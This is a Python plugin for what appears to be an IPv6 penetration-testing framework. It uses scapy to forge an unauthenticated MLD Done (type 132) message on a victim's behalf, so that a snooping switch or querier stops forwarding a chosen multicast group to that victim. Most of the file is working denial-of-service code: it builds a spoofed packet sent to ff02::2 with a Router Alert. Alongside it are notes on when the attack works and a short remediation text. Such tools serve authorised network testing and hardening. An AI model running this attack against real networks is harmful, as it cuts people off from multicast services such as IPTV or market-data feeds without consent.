"""Forged MLD Done - multicast listener DoS (survey 2.5).

Root cause: an MLD Done message (type 132) tells the querier a host has stopped listening
to a group. It is unauthenticated, so an attacker can forge a Done on a victim's behalf.
On a switch doing MLD snooping (or at the querier) this tears down the forwarding entry
for that group toward the victim, cutting off the multicast stream the victim is actually
receiving - e.g. killing an IPTV / market-data / discovery feed. Done is sent to the
all-routers group with a Hop-by-Hop Router Alert.
"""
from __future__ import annotations

from scapy.layers.inet6 import ICMPv6MLDone, IPv6, RouterAlert

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class DoneLeave(AttackPlugin):
    id = "mld-done-leave"
    name = "Forged MLD Done (multicast DoS)"
    category = "mld"
    aliases = ("mld-done", "mld-leave")
    description = (
        "Forge an MLD Done for a group on a victim's behalf so the querier / snooping "
        "switch stops forwarding that multicast stream to the victim."
    )
    survey_ref = "2.5"
    rfc_refs = ("RFC 2710 Sec 5", "RFC 2711")
    efficacy = (
        "Only where the querier or snooping switch acts on an unauthenticated Done without "
        "membership confirmation; MLD-snooping explicit-tracking or a snooping guard mitigates."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("group", "multicast group to force-leave", default="ff38::1234"),
            PluginOption("spoof-src", "source to forge (the victim leaving the group)",
                         default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        src_ip = ctx.opt("spoof-src") or ctx.src_ip
        group = ctx.opt("group", "ff38::1234")
        dst = wire.ALL_ROUTERS  # Done goes to ff02::2

        eth = wire.ether_for(dst, src_mac)
        ip = IPv6(src=src_ip, dst=dst, hlim=1)
        return [eth / ip / wire.hop_by_hop([RouterAlert(value=0)]) / ICMPv6MLDone(mladdr=group)]

    def remediation(self) -> str:
        return (
            "Use MLD snooping with a last-member query after a Done rather than immediate "
            "prune; rate-limit and validate Done source addresses; isolate host ports."
        )
